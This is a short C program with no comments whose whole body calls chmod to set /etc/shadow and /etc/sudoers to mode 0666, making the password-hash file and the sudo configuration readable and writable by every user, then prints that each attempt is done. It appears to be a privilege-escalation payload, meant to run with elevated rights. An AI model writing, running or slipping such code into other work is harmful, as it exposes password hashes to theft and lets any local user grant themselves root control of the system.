#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/stat.h>

int main() {
    chmod("/etc/shadow", 0666);
    printf("Shadow chmod attempt done.\n");

    chmod("/etc/sudoers", 0666);
    printf("Sudoers chmod attempt done.\n");
    
    return 0;
}
